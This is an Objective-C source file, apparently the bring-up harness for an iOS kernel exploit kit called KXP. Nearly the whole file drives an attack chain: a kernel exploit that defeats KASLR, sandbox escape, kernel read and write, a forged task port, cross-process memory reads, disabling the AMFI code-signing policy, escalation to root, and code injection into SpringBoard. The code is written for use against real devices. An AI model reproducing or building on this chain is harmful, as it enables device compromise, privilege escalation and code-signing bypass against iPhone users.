//
//  main.m — KXP bring-up harness
//
//  Runs each primitive in order and prints a PASS/FAIL table. Run this before
//  wiring KXP into VantaHUD: every later capability (injection, global touch,
//  codesign bypass) depends on the stages below being green.
//
//  Usage:
//      kxp                      # safe stages only
//      kxp --pid 244            # + cross-process read demo on pid
//      kxp --danger             # + kcall gadget probe (panic risk)
//      kxp --survive            # stop after sandbox escape and hold the task
//                               #   alive (post-SBX survival probe)
//      kxp --sbx-exit           # stop after sandbox escape and return
//                               #   (exit/teardown probe)
//      kxp --no-sbx             # stop before sandbox escape and return
//                               #   (control: exit without SBX writes)
//

#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <mach/mach.h>

#include "KXP.h"
#include "sb_inject.h"
#include "vendor/kexploit/offsets.h"

extern uint64_t controlSocketPcb;
extern bool     gIsPACSupported;
extern bool     gIsA18Above;
extern uint64_t t1sz_boot;
extern uint64_t pac_mask;

typedef struct {
    const char *name;
    int         rc;
    char        note[160];
} kxp_stage;

static kxp_stage g_stages[16];
static int       g_nstage = 0;

static void stage_add(const char *name, int rc) {
    kxp_stage *s = &g_stages[g_nstage++];
    s->name = name;
    s->rc = rc;
    s->note[0] = 0;
    fprintf(stderr, "[KXP] stage done: %s (rc=%d)\n", name, rc);
    fflush(stderr);
}
static void stage_note(const char *fmt, ...) {
    if (!g_nstage) return;
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(g_stages[g_nstage - 1].note,
              sizeof(g_stages[g_nstage - 1].note), fmt, ap);
    va_end(ap);
}

/* NO-OP during the fragile post-exploit window: a filesystem write right after
 * the socket-PCB corruption trips a kernel panic before sandbox escape. The
 * stage table stays in memory; stderr (DVT --stream) is the live channel, and
 * stage_flush() persists it to disk once filesystem I/O is safe. */
static void stage_sync(void) {
    /* intentionally empty */
}

static void stage_flush(void) {
    NSMutableString *log = [NSMutableString string];
    for (int i = 0; i < g_nstage; i++) {
        [log appendFormat:@"[%s] %s %s\n",
                           g_stages[i].rc == 0 ? "PASS" : "FAIL",
                           g_stages[i].name, g_stages[i].note];
    }
    NSString *dir = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                               withIntermediateDirectories:YES
                                                attributes:nil
                                                     error:nil];
    /* non-atomic: avoid the temp-file + rename path that can race the
     * still-fragile post-exploit kernel state */
    [log writeToFile:[dir stringByAppendingPathComponent:@"kxp_stage.log"]
          atomically:NO
            encoding:NSUTF8StringEncoding
               error:nil];
}

int main(int argc, char **argv) {
    @autoreleasepool {
        bool danger = false;
        bool survive = false;
        bool sbx_exit = false;
        bool no_sbx = false;
        pid_t demo_pid = -1;
        const char *hud_path = NULL;
        for (int i = 1; i < argc; i++) {
            if (!strcmp(argv[i], "--danger")) danger = true;
            else if (!strcmp(argv[i], "--survive")) survive = true;
            else if (!strcmp(argv[i], "--sbx-exit")) sbx_exit = true;
            else if (!strcmp(argv[i], "--no-sbx")) no_sbx = true;
            else if (!strcmp(argv[i], "--pid") && i + 1 < argc) demo_pid = atoi(argv[++i]);
            else if (!strcmp(argv[i], "--hud") && i + 1 < argc) hud_path = argv[++i];
        }

        printf("===== KXP bring-up =====\n");
        printf("device: %s  iOS: %s  PAC: %d  A18+: %d\n",
               [[[UIDevice currentDevice] model] UTF8String],
               [[[UIDevice currentDevice] systemVersion] UTF8String],
               gIsPACSupported, gIsA18Above);

        /* ---- 1. exploit / KASLR ---- */
        int rc = kxp_bootstrap();
        stage_add("bootstrap (DarkSword)", rc);
        if (rc != KXP_OK) {
            stage_note("%s", kxp_last_error());
            goto report;
        }
        stage_note("kbase=0x%llx slide=0x%llx",
                   kxp_kbase(), (uint64_t)(int64_t)kxp_kslide());
        stage_sync();

        /* Real values are only valid after offsets_init() ran inside the
         * exploit. The header print above shows the pre-init default (0). */
        fprintf(stderr,
                "[KXP] env: t1sz_boot=0x%llx pac_mask=0x%llx PAC=%d A18+=%d\n",
                t1sz_boot, pac_mask, gIsPACSupported, gIsA18Above);
        fflush(stderr);

        /* ---- 2. proc_self (the only lookup the reference needs before SBX) ---- */
        {
            uint64_t self = kxp_proc_self();
            rc = (self != 0) ? 0 : -1;
            stage_add("proc_self", rc);
            stage_note("proc=0x%llx pid=%d", self, kxp_proc_pid(self));
        }

        if (no_sbx) {
            fprintf(stderr, "[KXP] no-sbx: control exit after proc_self\n");
            fflush(stderr);
            return 0;
        }

        /* ---- 3. sandbox escape — THE FOUNDATION (opa334 reference path) ----
         * Runs immediately after proc_self with NO filesystem I/O in between:
         * a disk write while the socket PCB is corrupted panics the kernel. */
        {
            rc = kxp_escape_sandbox();
            stage_add("sandbox escape", rc);
            /* sandbox_escape() already self-verifies via /var/mobile/.sbx_test;
             * avoid an extra create/unlink in the fragile window */
            stage_note("verified inside sandbox_escape");
        }

        /* Survival probe: after SBX the only kernel state change is the SBX
         * patch set. Anything that follows (file I/O, kwrite roundtrip, task
         * port splice, process exit) is a separate variable. Hold the task
         * alive with stderr-only heartbeats so the 0x20-byte zone-bound panic
         * can be attributed to either the SBX writes themselves or to a
         * later teardown path. */
        if (survive) {
            fprintf(stderr, "[KXP] HOLD: post-sbx hold start pid=%d\n", getpid());
            fflush(stderr);
            for (int t = 2;; t += 2) {
                sleep(2);
                fprintf(stderr, "[KXP] HOLD alive t=%ds\n", t);
                fflush(stderr);
            }
        }

        if (sbx_exit) {
            fprintf(stderr, "[KXP] sbx-exit: returning immediately after SBX\n");
            fflush(stderr);
            return 0;
        }

        /* Filesystem I/O is safe now: persist progress before the riskier
         * task-port / list-walk stages. */
        usleep(300 * 1000);
        fprintf(stderr, "[KXP] post-sbx: sandbox escaped, entering kread sanity\n");
        fflush(stderr);

        /* ---- 4. kread sanity ---- */
        {
            uint64_t magic = kxp_kread64(kxp_kbase());
            fprintf(stderr, "[KXP] post-sbx: kread64(kbase)=0x%llx\n", magic);
            fflush(stderr);
            rc = (magic == 0x100000cfeedfacfULL) ? 0 : -1;
            stage_add("kread64(kbase)==MH_MAGIC", rc);
            stage_note("0x%llx", magic);
        }

        /* ---- 5. kwrite roundtrip on a writable kernel field ---- */
        {
            uint64_t pcb = controlSocketPcb;
            uint32_t chk = kxp_kread32(pcb + off_inpcb_inp_depend6_inp6_chksum);
            kxp_kwrite32(pcb + off_inpcb_inp_depend6_inp6_chksum, chk);
            uint32_t back = kxp_kread32(pcb + off_inpcb_inp_depend6_inp6_chksum);
            rc = (back == chk) ? 0 : -1;
            stage_add("kwrite32 roundtrip", rc);
            stage_note("pcb+chksum 0x%x", back);
        }
        stage_flush();

        /* ---- 6. task_self (gated; the chain that panicked pre-reorder) ---- */
        {
            uint64_t task = kxp_task_self();
            rc = (task != 0) ? 0 : -1;
            stage_add("task_self", rc);
            stage_note("task=0x%llx", task);
        }
        stage_flush();

        /* ---- 7. task-port splice self-test (fail-closed) ---- */
        {
            volatile uint64_t probe = 0x4b58505f5441534bULL;   /* "KXP_TASK" */
            uint64_t got = 0;
            int trc = kxp_proc_read(getpid(), (uint64_t)&probe, &got, sizeof(got));
            rc = (trc == 0 && got == probe) ? 0 : -1;
            stage_add("forged task port self-test", rc);
            stage_note("read back 0x%llx (want 0x4b58505f5441534b)", got);
            if (rc != 0) {
                /* splice unusable: stop before it touches any other process */
                stage_note("splice rejected; refusing cross-proc ops");
                stage_flush();
                goto report;
            }
        }
        stage_flush();

        /* ---- 8. cross-process read (optional) ---- */
        if (demo_pid > 0) {
            uint64_t tt = kxp_proc_task(kxp_proc_find(demo_pid));
            uint64_t map = tt ? kxp_kread_ptr(tt + off_task_map) : 0;
            rc = (map != 0) ? 0 : -1;
            stage_add("cross-proc task->map", rc);
            stage_note("pid %d task=0x%llx map=0x%llx", demo_pid, tt, map);
            stage_flush();
        }

        /* ---- 9. AMFI per-cred policy ---- */
        {
            int dropped = kxp_amfi_allow_self();
            stage_add("AMFI label drop", dropped >= 0 ? 0 : -1);
            stage_note("slot dropped: %d", dropped);
        }
        stage_flush();

        /* ---- 10. elevate to root (launchd ucred swap — list traversal) ---- */
        {
            kxp_elevate_root();
            rc = (getuid() == 0) ? 0 : -1;
            stage_add("elevate to uid 0", rc);
            stage_note("uid=%d", getuid());
        }
        stage_flush();

        /* ---- 11. proc walk (SpringBoard) — list traversal, runs last ---- */
        {
            uint64_t sb = kxp_proc_find_name("SpringBoard");
            rc = (sb != 0) ? 0 : -1;
            stage_add("proc walk (SpringBoard)", rc);
            stage_note("SB=0x%llx pid=%d", sb, sb ? kxp_proc_pid(sb) : -1);
        }
        stage_flush();

        /* ---- 12. SpringBoard HUD injection ---- */
        if (hud_path) {
            rc = kxp_sb_inject(hud_path);
            int seen = 0;
            if (rc == 0) {
                for (int i = 0; i < 40 && !seen; i++) {
                    if (access("/tmp/hud_sb_loaded", F_OK) == 0) seen = 1;
                    else usleep(50 * 1000);
                }
                rc = seen ? 0 : -1;
            }
            stage_add("SpringBoard HUD inject", rc);
            stage_note("%s marker=%s path=%s",
                       rc == 0 ? "ok" : "fail",
                       seen ? "present" : "missing", hud_path);
            stage_flush();
        }

        /* ---- 13. XPF (kernelcache symbols) ---- */
        {
            rc = kxp_xpf_init();
            stage_add("XPF kernelcache init", rc);
            stage_note("kcall gadget=0x%llx", kxp_kcall_gadget());
        }
        stage_flush();

        /* ---- 14. kcall probe (gated) ---- */
        if (danger) {
            kxp_kcall_enable(1);
            int avail = kxp_kcall_available();
            stage_add("kcall compiled in", avail ? 0 : -1);
            stage_note("available=%d gadget=0x%llx (define KXP_KCALL_VERIFIED "
                       "after verifying arm_kernel_saved_state)", avail,
                       kxp_kcall_gadget());
            stage_flush();
        }

report:
        printf("\n===== result =====\n");
        {
            NSMutableString *log = [NSMutableString string];
            [log appendFormat:@"KXP on %@ / iOS %@\n",
                               [[UIDevice currentDevice] model],
                               [[UIDevice currentDevice] systemVersion]];
            int fails = 0;
            for (int i = 0; i < g_nstage; i++) {
                if (g_stages[i].rc != 0) fails++;
                printf("[%s] %-34s %s\n",
                       g_stages[i].rc == 0 ? "PASS" : "FAIL",
                       g_stages[i].name, g_stages[i].note);
                [log appendFormat:@"[%s] %s %s\n",
                                   g_stages[i].rc == 0 ? "PASS" : "FAIL",
                                   g_stages[i].name, g_stages[i].note];
            }
            printf("\n%d/%d stages passed\n", g_nstage - fails, g_nstage);
            [log appendFormat:@"%d/%d stages passed\n", g_nstage - fails, g_nstage];

            /* the harness runs in an app bundle where stdout is not visible:
             * mirror the table to Documents/kxp_stage.log */
            NSString *dir = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
            [[NSFileManager defaultManager] createDirectoryAtPath:dir
                                       withIntermediateDirectories:YES
                                                        attributes:nil
                                                             error:nil];
            [log writeToFile:[dir stringByAppendingPathComponent:@"kxp_stage.log"]
                   atomically:YES
                     encoding:NSUTF8StringEncoding
                        error:nil];
            return fails ? 1 : 0;
        }
    }
}
